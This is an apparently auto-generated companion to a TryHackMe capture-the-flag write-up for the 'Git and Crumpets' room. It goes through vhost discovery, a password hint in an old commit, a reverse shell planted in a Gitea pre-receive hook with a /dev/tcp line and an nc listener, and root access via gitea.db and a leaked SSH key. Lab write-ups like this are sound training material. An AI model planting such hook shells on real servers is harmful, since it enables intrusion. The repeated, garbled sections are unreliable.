# Git and Crumpets

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9EE6F95B45898474`
> Repository: munazzir/Tryhackme-Writeup
> Original path: Git_and_Crumpets.md
> Source: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Git_and_Crumpets.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `networking`
**Platform:** Unknown
**Difficulty:** 

## Description

Git and Crumpet ============ Initial nmap scan

## Concept

Git and Crumpet ============ Initial nmap scan

## Objective

Reproduce the documented solution for Git and Crumpets and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- User Flag
- User Flag (command 2)
- User Flag (command 3)
- Root Flag

## Tools

nmap, curl, netcat, python, strings, file, hydra, git

## Phases

### flag_recovery: User Flag

When we visit website it redirect to youtube, so try to curl webpage for any hidden details. Look like another site virtually hosted, add git-and-crumpets.thm and git.git-and-crumpets.thm to /etc/hosts file and visit git.git-and-crumpets.thm. we come to this page but cannot do without accout so register account with any preffered name. when we go thought site we find old commit file with hint for password here http://git.git-and-crumpets.thm/scones/cant-touch-this/commits/branch/master can find

Documented artifact:
(...)
Nothing to see here, move along  
     Notice:  
         
       Hey guys,  
          I set up the dev repos at git.git-and-crumpets.thm, but I haven't gotten around to setting up the DNS yet.    
          In the meantime, here's a fun video I found!  
       Hydra  
     
(...)

### flag_recovery: User Flag (command 2)

When we visit website it redirect to youtube, so try to curl webpage for any hidden details. Look like another site virtually hosted, add git-and-crumpets.thm and git.git-and-crumpets.thm to /etc/hosts file and visit git.git-and-crumpets.thm. we come to this page but cannot do without accout so register account with any preffered name. when we go thought site we find old commit file with hint for password here http://git.git-and-crumpets.thm/scones/cant-touch-this/commits/branch/master can find

Documented artifact:
8tEXtDescription  
My 'Password' should be easy enough to guess  
E7V:W*555}  
&<A3Pr;5s  
L)';m}E)  
\IQG=;'1  
b9UfqEi 1

### flag_recovery: User Flag (command 3)

When we visit website it redirect to youtube, so try to curl webpage for any hidden details. Look like another site virtually hosted, add git-and-crumpets.thm and git.git-and-crumpets.thm to /etc/hosts file and visit git.git-and-crumpets.thm. we come to this page but cannot do without accout so register account with any preffered name. when we go thought site we find old commit file with hint for password here http://git.git-and-crumpets.thm/scones/cant-touch-this/commits/branch/master can find

```bash
add this line in pre-recevie "/bin/sh -i >& /dev/tcp/$IP/9999 0>&1"

start nc listner "nc -lvnp 9999"

goto Repository edit "README.md" add some random word and save
```

### flag_recovery: Root Flag

In path /var/lib/gitea/data you will find gitea.db database file for git server, if we tinker with it we might find something to get root flag. scone user have admin privilege now, lets goto git webpage and see any readable files. In explore page we find new repository. We found ssh key in here. http://git.git-and-crumpets.thm/root/backup/commit/0b23539d97978fc83b763ef8a4b3882d16e71d32 save the SSH key on your PC and login with it. Happy Hacking!!!

```bash
sqlite> .tables

access                     org_user
access_token               project
action                     project_board
attachment                 project_issue
collaboration              protected_branch
comment                    public_key
commit_status              pull_request
deleted_branch             reaction
deploy_key                 release
email_address              repo_indexer_status
email_hash                 repo_redirect
external_login_user        repo_topic
follow                     repo_transfer
gpg_key                    repo_unit
gpg_key_import             repository
hook_task                  review
issue                      session
issue_assignees            star
issue_dependency           stopwatch
issue_label                task
issue_user                 team
issue_watch                team_repo
label                      team_unit
language_stat              team_user
lfs_lock                   topic
lfs_meta_object            tracked_time
login_source               two_factor
milestone                  u2f_registration
mirror                     upload
notice                     user
notification               user_open_id
oauth2_application         user_redirect
oauth2_authorization_code  version
oauth2_grant               watch
oauth2_session             webhook

sqlite> .schema user

CREATE TABLE `user` (`id` INTEGER PRIMARY KEY AUTOINCREMENT NOT NULL, `lower_name` TEXT NOT NULL, `name` TEXT NOT NULL, `ful
l_name` TEXT NULL, `email` TEXT NOT NULL, `keep_email_private` INTEGER NULL, `email_notifications_preference` TEXT DEFAULT '
enabled' NOT NULL, `passwd` TEXT NOT NULL, `passwd_hash_algo` TEXT DEFAULT 'argon2' NOT NULL, `must_change_password` INTEGER
DEFAULT 0 NOT NULL, `login_type` INTEGER NULL, `login_source` INTEGER DEFAULT 0 NOT NULL, `login_name` TEXT NULL, `type` IN
TEGER NULL, `location` TEXT NULL, `website` TEXT NULL, `rands` TEXT NULL, `salt` TEXT NULL, `language` TEXT NULL, `descripti
on` TEXT NULL, `created_unix` INTEGER NULL, `updated_unix` INTEGER NULL, `last_login_unix` INTEGER NULL, `last_repo_visibili
ty` INTEGER NULL, `max_repo_creation` INTEGER DEFAULT -1 NOT NULL, `is_active` INTEGER NULL, `is_admin` INTEGER NULL, `is_re
stricted` INTEGER DEFAULT 0 NOT NULL, `allow_git_hook` INTEGER NULL, `allow_import_local` INTEGER NULL, `allow_create_organi
zation` INTEGER DEFAULT 1 NULL, `prohibit_login` INTEGER DEFAULT 0 NOT NULL, `avatar` TEXT NOT NULL, `avatar_email` TEXT NOT
NULL, `use_custom_avatar` INTEGER NULL, `num_followers` INTEGER NULL, `num_following` INTEGER DEFAULT 0 NOT NULL, `num_star
s` INTEGER NULL, `num_repos` INTEGER NULL, `num_teams` INTEGER NULL, `num_members` INTEGER NULL, `visibility` INTEGER DEFAUL
T 0 NOT NULL, `repo_admin_change_team_access` INTEGER DEFAULT 0 NOT NULL, `diff_view_style` TEXT DEFAULT '' NOT NULL, `theme
` TEXT DEFAULT '' NOT NULL, `keep_activity_private` INTEGER DEFAULT 0 NOT NULL);
CREATE UNIQUE INDEX `UQE_user_name` ON `user` (`name`);
CREATE UNIQUE INDEX
```

## Source

- Repository: `munazzir/Tryhackme-Writeup`
- Path: `Git_and_Crumpets.md`
- Commit: `f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e`
- URL: https://github.com/munazzir/Tryhackme-Writeup/blob/f5799777a1fc5c44d51eb2ec9c9408bc57a4d90e/Git_and_Crumpets.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
